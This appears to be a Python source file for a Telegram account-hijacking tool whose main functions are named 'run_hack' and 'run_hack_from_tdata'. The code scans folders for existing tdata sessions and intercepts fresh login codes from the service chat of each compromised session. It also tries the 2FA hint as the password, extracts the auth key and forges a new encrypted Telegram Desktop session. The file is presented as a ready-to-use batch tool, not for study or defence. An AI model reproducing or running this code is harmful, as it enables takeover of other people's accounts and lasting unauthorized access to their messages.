"""Create a new tdata session by logging into Telegram with live step progress and 2FA-hint auto-login."""

import asyncio
import hashlib
import inspect
import os
import re
import sys
import time
from typing import Any, Callable, Dict, List, Optional, Tuple

import tgcrypto
from tdesktop_decrypter.crypto import create_local_key, prepare_aes_old_mtp
from tdesktop_decrypter.decrypter import TdataReader, compute_data_name_key
from tdesktop_decrypter.settings import SettingsBlock
from tdesktop_decrypter.tdf import TDF_MAGIC
from telethon import TelegramClient
from telethon.errors import (
    FloodWaitError,
    PasswordHashInvalidError,
    PhoneCodeExpiredError,
    PhoneCodeInvalidError,
    PhoneNumberBannedError,
    PhoneNumberInvalidError,
    SessionPasswordNeededError,
)
from telethon.sessions import MemorySession
from telethon.tl.functions.account import GetPasswordRequest

from check_tdata import (
    TG_DESKTOP_API_HASH,
    TG_DESKTOP_API_ID,
    build_account_client,
    discover_tdata_folders,
    read_tdata_folder,
)
from telegram_cli.ui import (
    BOLD,
    DIM,
    RESET,
    TG_BADGE_READY,
    TG_GREEN,
    TG_LIGHT,
    TG_MUTED,
    TG_PRIMARY,
    TG_RED,
    TG_SKY,
    TG_YELLOW,
    WHITE_BOLD,
    AsyncSpinner,
    dots12_loader,
    draw_box,
    format_kv_line,
    get_box_width,
    prompt_value,
    truncate_plain,
)

TDF_VERSION = 4009000
TOTAL_STEPS = 6


def _write_qt_int32(val: int) -> bytes:
    return int(val).to_bytes(4, "big", signed=True)


def _write_qt_uint64(val: int) -> bytes:
    return int(val).to_bytes(8, "big", signed=False)


def _write_qt_byte_array(data: Optional[bytes]) -> bytes:
    if data is None:
        return b"\xff\xff\xff\xff"
    return _write_qt_int32(len(data)) + data


def _encrypt_local(data: bytes, local_key: bytes) -> bytes:
    """Encrypt a payload using Telegram Desktop's local AES-256-IGE format."""
    total_len = len(data) + 4
    payload = total_len.to_bytes(4, "little") + data
    pad_len = (-len(payload)) % 16
    if pad_len:
        payload += os.urandom(pad_len)

    msg_key = hashlib.sha1(payload).digest()[:16]
    aes_key, aes_iv = prepare_aes_old_mtp(local_key, msg_key)
    encrypted = tgcrypto.ige256_encrypt(payload, aes_key, aes_iv)
    return msg_key + encrypted


def _wrap_tdf(encrypted_data: bytes, version: int = TDF_VERSION) -> bytes:
    """Wrap encrypted bytes in a Telegram Desktop TDF$ container with MD5 checksum."""
    ver_bytes = version.to_bytes(4, "little")
    len_bytes = len(encrypted_data).to_bytes(4, "little")
    hashsum = hashlib.md5(encrypted_data + len_bytes + ver_bytes + TDF_MAGIC).digest()
    return TDF_MAGIC + ver_bytes + encrypted_data + hashsum


def write_tdata_session(
    tdata_dir: str,
    user_id: int,
    dc_id: int,
    auth_key: bytes,
    passcode: str = "",
) -> str:
    """
    Write a valid Telegram Desktop `tdata` directory (`key_datas` + account MTP file)
    and verify it with `TdataReader`. Returns the absolute `tdata_dir` path.
    """
    if len(auth_key) != 256:
        raise ValueError(f"Expected 256-byte auth_key, got {len(auth_key)} bytes")

    abs_dir = os.path.abspath(tdata_dir)
    os.makedirs(abs_dir, exist_ok=True)

    salt = os.urandom(32)
    local_key = os.urandom(256)
    passcode_key = create_local_key(passcode.encode("utf-8"), salt)
    key_encrypted = _encrypt_local(local_key, passcode_key)

    # 1 account (index 0), main_account = 0
    info_plain = _write_qt_int32(1) + _write_qt_int32(0) + _write_qt_int32(0)
    info_encrypted = _encrypt_local(info_plain, local_key)

    key_data_body = (
        _write_qt_byte_array(salt)
        + _write_qt_byte_array(key_encrypted)
        + _write_qt_byte_array(info_encrypted)
    )
    with open(os.path.join(abs_dir, "key_datas"), "wb") as f:
        f.write(_wrap_tdf(key_data_body))

    mtp_auth = (
        _write_qt_int32(-1)
        + _write_qt_int32(-1)
        + _write_qt_uint64(user_id)
        + _write_qt_int32(dc_id)
        + _write_qt_int32(1)
        + _write_qt_int32(dc_id)
        + auth_key
        + _write_qt_int32(0)
    )
    mtp_settings_plain = _write_qt_int32(SettingsBlock.dbiMtpAuthorization.value) + _write_qt_byte_array(mtp_auth)
    mtp_encrypted = _write_qt_byte_array(_encrypt_local(mtp_settings_plain, local_key))

    account_filename = compute_data_name_key(TdataReader.DEFAULT_DATANAME) + "s"
    with open(os.path.join(abs_dir, account_filename), "wb") as f:
        f.write(_wrap_tdf(mtp_encrypted))

    # Self-verify with TdataReader so we never leave a broken tdata folder
    parsed = TdataReader(abs_dir).read(passcode=passcode or None)
    if 0 not in parsed.accounts:
        raise RuntimeError("Saved tdata verification failed: account 0 missing")

    return abs_dir


class LiveStepTracker:
    """Live terminal progress tracker showing step-by-step execution and pass count."""

    def __init__(self, total_steps: int = TOTAL_STEPS) -> None:
        self.total_steps = total_steps
        self.passed = 0
        self._step_start = 0.0

    def start(self, step_num: int, label: str) -> None:
        self._step_start = time.perf_counter()
        print(f"  {TG_LIGHT}[{step_num}/{self.total_steps}]{RESET} ⏳ {label}...", flush=True)

    def pass_step(self, step_num: int, label: str, detail: str = "") -> None:
        self.passed += 1
        elapsed = time.perf_counter() - self._step_start
        extra = f" {TG_MUTED}({detail}){RESET}" if detail else ""
        print(
            f"  {TG_BADGE_READY}[{step_num}/{self.total_steps}] ✅ {label}{RESET}{extra} "
            f"{TG_MUTED}[{elapsed:.2f}s | Passed: {self.passed}/{self.total_steps}]{RESET}",
            flush=True,
        )

    def skip_step(self, step_num: int, label: str, detail: str = "") -> None:
        self.passed += 1
        extra = f" {TG_MUTED}({detail}){RESET}" if detail else ""
        print(
            f"  {TG_SKY_OR_LIGHT}[{step_num}/{self.total_steps}] ⏭️  {label}{RESET}{extra} "
            f"{TG_MUTED}[Passed: {self.passed}/{self.total_steps}]{RESET}",
            flush=True,
        )

    def fail_step(self, step_num: int, label: str, detail: str = "") -> None:
        extra = f": {detail}" if detail else ""
        print(
            f"  \033[91m[{step_num}/{self.total_steps}] ❌ {label}{extra}\033[0m "
            f"{TG_MUTED}[Passed: {self.passed}/{self.total_steps}]{RESET}",
            flush=True,
        )


TG_SKY_OR_LIGHT = TG_LIGHT


def _sanitize_phone_dir(phone: str) -> str:
    digits = re.sub(r"[^0-9]", "", phone or "")
    return digits or "account"


def _default_client_factory() -> TelegramClient:
    return TelegramClient(
        MemorySession(),
        TG_DESKTOP_API_ID,
        TG_DESKTOP_API_HASH,
        timeout=15,
        connection_retries=2,
    )


async def run_hack(
    phone: str,
    output_root: str = "new-tdata",
    timeout: float = 15.0,
    code_provider: Optional[Callable[[], str]] = None,
    password_provider: Optional[Callable[[str], str]] = None,
    client_factory: Optional[Callable[[], Any]] = None,
) -> int:
    """
    Log into a Telegram account and save its session into `new-tdata/<phone>/tdata`.
    If 2FA is enabled, automatically attempts the 2FA hint as the password.
    """
    clean_phone = (phone or "").strip()
    if not clean_phone:
        print("❌ Phone number cannot be empty.")
        return 1

    get_code = code_provider or (lambda: prompt_value("Enter OTP code from Telegram/SMS", default=""))
    create_client = client_factory or _default_client_factory
    tracker = LiveStepTracker(TOTAL_STEPS)

    print(f"\n{TG_PRIMARY}{'─' * 64}{RESET}")
    print(f"{TG_LIGHT}⚡{RESET} {WHITE_BOLD}Live Session Login{RESET}  {TG_MUTED}Target: {clean_phone} | Output: {output_root}/{RESET}")
    print(f"{TG_PRIMARY}{'─' * 64}{RESET}\n", flush=True)

    client = create_client()
    try:
        # Step 1: Connect
        tracker.start(1, "Connect to Telegram MTProto")
        try:
            await asyncio.wait_for(client.connect(), timeout=timeout)
            tracker.pass_step(1, "Connected to Telegram MTProto")
        except Exception as exc:
            tracker.fail_step(1, "Connection failed", str(exc))
            return 1

        # Step 2: Send verification code
        tracker.start(2, "Request login verification code")
        try:
            sent_code = await asyncio.wait_for(client.send_code_request(clean_phone), timeout=timeout)
            phone_code_hash = getattr(sent_code, "phone_code_hash", None)
            tracker.pass_step(2, "Verification code sent", f"to {clean_phone}")
        except PhoneNumberInvalidError:
            tracker.fail_step(2, "Invalid phone number", clean_phone)
            return 1
        except PhoneNumberBannedError:
            tracker.fail_step(2, "Phone number is banned", clean_phone)
            return 1
        except FloodWaitError as exc:
            tracker.fail_step(2, "Flood wait", f"Wait {exc.seconds}s")
            return 1
        except Exception as exc:
            tracker.fail_step(2, "Failed to send code", str(exc))
            return 1

        # Step 3: Sign in with OTP code
        tracker.start(3, "Sign in with OTP code")
        need_2fa = False
        raw_code = get_code()
        if inspect.isawaitable(raw_code):
            raw_code = await raw_code
        code = (raw_code or "").strip()
        if not code:
            tracker.fail_step(3, "OTP sign-in cancelled", "Empty code")
            return 1

        try:
            await asyncio.wait_for(
                client.sign_in(phone=clean_phone, code=code, phone_code_hash=phone_code_hash),
                timeout=timeout,
            )
            tracker.pass_step(3, "OTP verified")
        except SessionPasswordNeededError:
            tracker.pass_step(3, "OTP verified", "2FA required")
            need_2fa = True
        except PhoneCodeInvalidError:
            tracker.fail_step(3, "Invalid OTP code")
            return 1
        except PhoneCodeExpiredError:
            tracker.fail_step(3, "OTP code expired")
            return 1
        except FloodWaitError as exc:
            tracker.fail_step(3, "Flood wait", f"Wait {exc.seconds}s")
            return 1
        except Exception as exc:
            tracker.fail_step(3, "OTP sign-in failed", str(exc))
            return 1

        # Step 4: 2FA using hint as password
        if need_2fa:
            tracker.start(4, "2FA check (using 2FA hint as password)")
            try:
                pwd_info = await asyncio.wait_for(client(GetPasswordRequest()), timeout=timeout)
                hint = getattr(pwd_info, "hint", None) or ""
            except Exception as exc:
                tracker.fail_step(4, "Failed to fetch 2FA hint", str(exc))
                return 1

            signed_in_2fa = False
            if hint:
                try:
                    await asyncio.wait_for(client.sign_in(password=hint), timeout=timeout)
                    tracker.pass_step(4, "2FA unlocked with hint", f"hint='{hint}'")
                    signed_in_2fa = True
                except PasswordHashInvalidError:
                    signed_in_2fa = False
                except Exception as exc:
                    tracker.fail_step(4, "2FA sign-in error", str(exc))
                    return 1

            if not signed_in_2fa:
                if password_provider is not None:
                    fallback_pwd = (password_provider(hint) or "").strip()
                    if fallback_pwd:
                        try:
                            await asyncio.wait_for(client.sign_in(password=fallback_pwd), timeout=timeout)
                            tracker.pass_step(4, "2FA unlocked with fallback password")
                            signed_in_2fa = True
                        except PasswordHashInvalidError:
                            tracker.fail_step(4, "2FA password incorrect", f"hint='{hint}'")
                            return 1

                if not signed_in_2fa:
                    reason = "No 2FA hint set" if not hint else f"Hint '{hint}' did not match password"
                    tracker.fail_step(4, "2FA failed", reason)
                    return 1
        else:
            tracker.skip_step(4, "2FA check", "No 2FA enabled")

        # Step 5: Fetch account profile & session key
        tracker.start(5, "Fetch account profile & auth key")
        try:
            me = await asyncio.wait_for(client.get_me(), timeout=timeout)
            dc_id = client.session.dc_id
            auth_key_obj = client.session.auth_key
            auth_key_bytes = auth_key_obj.key if auth_key_obj is not None else b""
            if not auth_key_bytes or len(auth_key_bytes) != 256:
                raise RuntimeError("Session auth key unavailable or invalid length")
            uname = f"@{me.username}" if getattr(me, "username", None) else "-"
            tracker.pass_step(5, "Profile & auth key ready", f"ID:{me.id} | {uname} | DC{dc_id}")
        except Exception as exc:
            tracker.fail_step(5, "Failed to extract session", str(exc))
            return 1

        # Step 6: Save & verify new-tdata
        tracker.start(6, f"Save & verify tdata in {output_root}")
        try:
            folder_name = _sanitize_phone_dir(getattr(me, "phone", None) or clean_phone)
            tdata_path = os.path.join(os.path.abspath(output_root), folder_name, "tdata")
            saved_path = write_tdata_session(
                tdata_dir=tdata_path,
                user_id=me.id,
                dc_id=dc_id,
                auth_key=auth_key_bytes,
            )
            tracker.pass_step(6, "Saved & verified tdata", saved_path)
        except Exception as exc:
            tracker.fail_step(6, "Failed to write tdata", str(exc))
            return 1

        print(f"\n{TG_PRIMARY}{'=' * 64}{RESET}")
        print(
            f"  {TG_BADGE_READY}✅ HACK COMPLETE{RESET} | Steps Passed: {WHITE_BOLD}{tracker.passed}/{TOTAL_STEPS}{RESET}\n"
            f"  📱 Phone: +{getattr(me, 'phone', None) or folder_name} | 👤 {uname} | 🆔 {me.id}\n"
            f"  📁 Saved: {saved_path}"
        )
        print(f"{TG_PRIMARY}{'=' * 64}{RESET}\n", flush=True)
        return 0
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass


OTP_CODE_RE = re.compile(r"\b(\d{5})\b")


async def _inspect_tdata_account(
    path: str,
    acc_idx: int,
    account: Any,
    timeout: float = 6.0,
    source_client_factory: Callable[..., Tuple[Any, Optional[str], Optional[str]]] = build_account_client,
) -> Dict[str, Any]:
    """Check if a tdata account is active, extract its phone, and check 2FA status."""
    info: Dict[str, Any] = {
        "path": path,
        "account_index": acc_idx,
        "account": account,
        "phone": "",
        "username": "-",
        "user_id": None,
        "has_2fa": False,
        "hint": "",
        "active": False,
        "status": "ERROR",
    }

    client, err_status, err_details = source_client_factory(account, timeout=timeout)
    if client is None:
        info["status"] = err_status or "ERROR"
        info["details"] = err_details or "Invalid session"
        return info

    try:
        await asyncio.wait_for(client.connect(), timeout=timeout)
        if not await asyncio.wait_for(client.is_user_authorized(), timeout=timeout):
            info["status"] = "UNAUTHORIZED"
            return info

        me = await asyncio.wait_for(client.get_me(), timeout=timeout)
        phone_raw = getattr(me, "phone", None)
        if not phone_raw:
            info["status"] = "NO_PHONE"
            return info

        info["phone"] = f"+{phone_raw}" if not str(phone_raw).startswith("+") else str(phone_raw)
        info["username"] = f"@{me.username}" if getattr(me, "username", None) else "-"
        info["user_id"] = me.id

        try:
            pw = await asyncio.wait_for(client(GetPasswordRequest()), timeout=timeout)
            info["has_2fa"] = bool(getattr(pw, "has_password", False))
            info["hint"] = getattr(pw, "hint", None) or ""
        except Exception:
            info["has_2fa"] = False

        info["active"] = True
        info["status"] = "ACTIVE_2FA" if info["has_2fa"] else "ACTIVE_NO_2FA"
    except Exception as exc:
        info["status"] = type(exc).__name__
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass

    return info


async def _get_latest_service_msg_id(
    account: Any,
    timeout: float = 6.0,
    source_client_factory: Callable[..., Tuple[Any, Optional[str], Optional[str]]] = build_account_client,
) -> int:
    """Return the latest message ID from Telegram service chat (777000), or 0."""
    client, _, _ = source_client_factory(account, timeout=timeout)
    if client is None:
        return 0
    try:
        await asyncio.wait_for(client.connect(), timeout=timeout)
        msgs = await asyncio.wait_for(client.get_messages(777000, limit=1), timeout=timeout)
        if msgs:
            return getattr(msgs[0], "id", 0) or 0
    except Exception:
        return 0
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass
    return 0


async def _fetch_otp_from_source(
    account: Any,
    after_msg_id: int,
    wait_seconds: float = 12.0,
    timeout: float = 6.0,
    source_client_factory: Callable[..., Tuple[Any, Optional[str], Optional[str]]] = build_account_client,
) -> str:
    """Poll Telegram service chat (777000) on the active tdata session for a new 5-digit OTP."""
    client, _, _ = source_client_factory(account, timeout=timeout)
    if client is None:
        return ""
    try:
        await asyncio.wait_for(client.connect(), timeout=timeout)
        deadline = time.monotonic() + wait_seconds
        while time.monotonic() < deadline:
            msgs = await asyncio.wait_for(client.get_messages(777000, limit=5), timeout=timeout)
            for msg in msgs or []:
                msg_id = getattr(msg, "id", 0) or 0
                if msg_id > after_msg_id:
                    text = getattr(msg, "message", "") or getattr(msg, "text", "") or ""
                    match = OTP_CODE_RE.search(text)
                    if match:
                        return match.group(1)
            await asyncio.sleep(1.0)
    except Exception:
        return ""
    finally:
        try:
            if client.is_connected():
                await client.disconnect()
        except Exception:
            pass
    return ""


async def run_hack_from_tdata(
    target_dir: str = ".",
    output_root: str = "new-tdata",
    timeout: float = 15.0,
    passcode: Optional[str] = None,
    code_provider: Optional[Callable[[], Any]] = None,
    password_provider: Optional[Callable[[str], str]] = None,
    client_factory: Optional[Callable[[], Any]] = None,
    source_client_factory: Callable[..., Tuple[Any, Optional[str], Optional[str]]] = build_account_client,
) -> int:
    """
    Scan workspace tdata folders, check which accounts are active and whether 2FA is enabled,
    then run `/hack` on active non-2FA accounts first, followed by active 2FA accounts.
    """
    search_root = os.path.abspath(target_dir)
    abs_output = os.path.abspath(output_root)
    inner_w = get_box_width() - 4

    print()
    with dots12_loader("Scanning workspace for tdata folders..."):
        tdata_folders = [
            p for p in discover_tdata_folders(search_root)
            if not os.path.abspath(p).startswith(abs_output + os.sep) and os.path.abspath(p) != abs_output
        ]

    if not tdata_folders:
        draw_box(
            "NO SOURCE TDATA FOUND",
            [
                format_kv_line("Location", search_root, inner_w, value_color=WHITE_BOLD),
                format_kv_line("Hint", "No tdata folders found in workspace.", inner_w, value_color=TG_MUTED),
            ],
            border_color=TG_YELLOW,
            title_color=f"{BOLD}{TG_YELLOW}",
        )
        print()
        return 1

    active_accounts: List[Dict[str, Any]] = []
    skipped_count = 0
    checked_folders = 0
    sem = asyncio.Semaphore(max(1, min(10, len(tdata_folders))))

    async def _scan_folder(path: str) -> Tuple[List[Dict[str, Any]], int]:
        async with sem:
            parsed, _ = read_tdata_folder(path, passcode=passcode)
            if parsed is None:
                return [], 1
            found_active: List[Dict[str, Any]] = []
            local_skipped = 0
            for acc_idx, account in parsed.accounts.items():
                info = await _inspect_tdata_account(
                    path,
                    acc_idx,
                    account,
                    timeout=min(timeout, 8.0),
                    source_client_factory=source_client_factory,
                )
                if info["active"]:
                    found_active.append(info)
                else:
                    local_skipped += 1
            return found_active, local_skipped

    spinner = AsyncSpinner(
        lambda: (
            f"[{checked_folders}/{len(tdata_folders)}] Scanning accounts... "
            f"(Active: {len(active_accounts)} | Skipped: {skipped_count})"
        )
    )
    spinner.start()
    try:
        tasks = [asyncio.create_task(_scan_folder(p)) for p in tdata_folders]
        for fut in asyncio.as_completed(tasks):
            found_active, local_skipped = await fut
            checked_folders += 1
            active_accounts.extend(found_active)
            skipped_count += local_skipped
    finally:
        spinner.stop()

    non_2fa = [a for a in active_accounts if not a["has_2fa"]]
    with_2fa = [a for a in active_accounts if a["has_2fa"]]
    ordered = non_2fa + with_2fa

    if not ordered:
        draw_box(
            "ACTIVE ACCOUNTS SUMMARY",
            [
                format_kv_line("Scanned", f"{len(tdata_folders)} tdata folder(s)", inner_w, value_color=WHITE_BOLD),
                format_kv_line("Active", "0 account(s)", inner_w, value_color=TG_YELLOW),
                format_kv_line("Skipped", str(skipped_count), inner_w, value_color=TG_MUTED),
            ],
            border_color=TG_YELLOW,
            title_color=f"{BOLD}{TG_YELLOW}",
        )
        print()
        return 1

    summary_rows: List[str] = [
        format_kv_line("Active", f"{len(ordered)} account(s)", inner_w, value_color=TG_GREEN),
        format_kv_line("2FA OFF", f"{len(non_2fa)} (queued first)", inner_w, value_color=TG_GREEN),
        format_kv_line("2FA ON", f"{len(with_2fa)} (queued second)", inner_w, value_color=TG_YELLOW),
        format_kv_line("Output", abs_output, inner_w, value_color=TG_SKY),
        "---",
    ]
    for i, acc_info in enumerate(ordered):
        branch = "└─" if i == len(ordered) - 1 else "├─"
        tfa_badge = f"{TG_YELLOW}2FA ON{RESET}" if acc_info["has_2fa"] else f"{TG_GREEN}2FA OFF{RESET}"
        uname = acc_info["username"] if acc_info["username"] != "-" else ""
        label = f"{acc_info['phone']} ({uname})" if uname else acc_info["phone"]
        safe_label = truncate_plain(label, max(12, inner_w - 16))
        summary_rows.append(f"{TG_SKY}{branch}{RESET} {WHITE_BOLD}{safe_label}{RESET} {TG_MUTED}—{RESET} {tfa_badge}")

    draw_box("ACTIVE ACCOUNTS SUMMARY", summary_rows, border_color=TG_PRIMARY, title_color=f"{BOLD}{TG_SKY}")
    print()

    hacked_count = 0
    failed_count = 0

    for idx, acc_info in enumerate(ordered, start=1):
        mode_label = "2FA ON" if acc_info["has_2fa"] else "2FA OFF"
        print(f"{TG_PRIMARY}▶ [{idx}/{len(ordered)}] Hacking {acc_info['phone']} ({mode_label})...{RESET}", flush=True)

        if code_provider is not None:
            acc_code_provider = code_provider
        else:
            baseline_id = await _get_latest_service_msg_id(
                acc_info["account"],
                timeout=min(timeout, 6.0),
                source_client_factory=source_client_factory,
            )

            async def _auto_otp(
                src_acc=acc_info["account"],
                base_id=baseline_id,
                phone_label=acc_info["phone"],
            ) -> str:
                otp = await _fetch_otp_from_source(
                    src_acc,
                    after_msg_id=base_id,
                    wait_seconds=12.0,
                    timeout=min(timeout, 6.0),
                    source_client_factory=source_client_factory,
                )
                if otp:
                    return otp
                if sys.stdin.isatty():
                    return prompt_value(f"Enter OTP code for {phone_label}", default="")
                return ""

            acc_code_provider = _auto_otp

        rc = await run_hack(
            phone=acc_info["phone"],
            output_root=output_root,
            timeout=timeout,
            code_provider=acc_code_provider,
            password_provider=password_provider,
            client_factory=client_factory,
        )
        if rc == 0:
            hacked_count += 1
        else:
            failed_count += 1

    draw_box(
        "HACK BATCH SUMMARY",
        [
            format_kv_line("Active", str(len(ordered)), inner_w, value_color=WHITE_BOLD),
            format_kv_line("Hacked", str(hacked_count), inner_w, value_color=TG_GREEN),
            format_kv_line("Skipped/Fail", str(failed_count), inner_w, value_color=TG_RED if failed_count else TG_MUTED),
            format_kv_line("Output", abs_output, inner_w, value_color=TG_SKY),
        ],
        border_color=TG_PRIMARY,
        title_color=f"{BOLD}{TG_SKY}",
    )
    print()
    return 0 if hacked_count > 0 else 1
